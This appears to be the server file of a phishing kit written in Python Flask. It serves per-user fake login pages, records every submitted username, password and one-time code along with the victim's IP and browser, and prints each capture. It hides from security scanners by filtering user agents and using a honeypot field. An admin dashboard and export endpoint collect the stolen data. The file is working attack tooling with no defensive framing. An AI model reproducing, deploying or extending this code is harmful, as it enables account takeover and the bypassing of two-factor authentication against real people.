# server/app.py
import os
from flask import Flask, request, redirect, send_from_directory, jsonify, render_template, abort
from core import storage
from core.utils import is_bot
from config import CONFIG

app = Flask(__name__, static_folder="../static", static_url_path="/static")
app.jinja_loader.searchpath.append(
    os.path.join(os.path.dirname(__file__), "..", "templates")
)

@app.route("/health")
def health():
    return jsonify(storage.stats())

@app.route("/p/<username>")
def page(username):
    path = os.path.join(CONFIG["page_dir"], f"{username}.html")
    if not os.path.exists(path):
        abort(404)
    return send_from_directory(CONFIG["page_dir"], f"{username}.html")

@app.route("/login", methods=["POST"])
def login():
    ua = request.headers.get("User-Agent", "")
    if is_bot(ua, CONFIG["blocked_uas"]):
        print("[bot] blocked credential submission:", ua)
        return redirect(f"/p/{request.form.get('username','index')}?otp=1")

    # honeypot check
    if request.form.get(CONFIG["honeypot_field"]):
        print("[bot] honeypot tripped")
        return redirect(f"/p/{request.form.get('username','index')}?otp=1")

    ident = request.form.get("identifier", "")
    user  = request.form.get("username") or ident
    pwd   = request.form.get("password", "")

    storage.save("credentials",
                 username=user, identifier=ident, password=pwd,
                 ip=request.remote_addr, ua=ua)
    print(f"[!] CREDS  user={user!r}  pwd={pwd!r}")
    return redirect(f"/p/{user}?otp=1")

@app.route("/otp", methods=["POST"])
def otp():
    ua = request.headers.get("User-Agent", "")
    code = request.form.get("otp", "")
    user = request.form.get("username", "")
    storage.save("otp", username=user, otp=code,
                 ip=request.remote_addr, ua=ua)
    print(f"[!] OTP    user={user!r}  code={code!r}")
    return redirect("/p/success.html")

# ---- Admin ----
@app.route("/admin")
def dashboard():
    return render_template("dashboard.html",
                           stats=storage.stats(),
                           captures=storage.all_captures())

@app.route("/admin/api/captures")
def api_captures():
    return jsonify(storage.all_captures())

@app.route("/admin/export")
def export():
    return app.response_class(storage.export_json(),
                              mimetype="application/json",
                              headers={"Content-Disposition":
                                       "attachment; filename=captures.json"})

if __name__ == "__main__":
    app.run(host=CONFIG["listen_host"],
            port=CONFIG["listen_port"],
            debug=False)
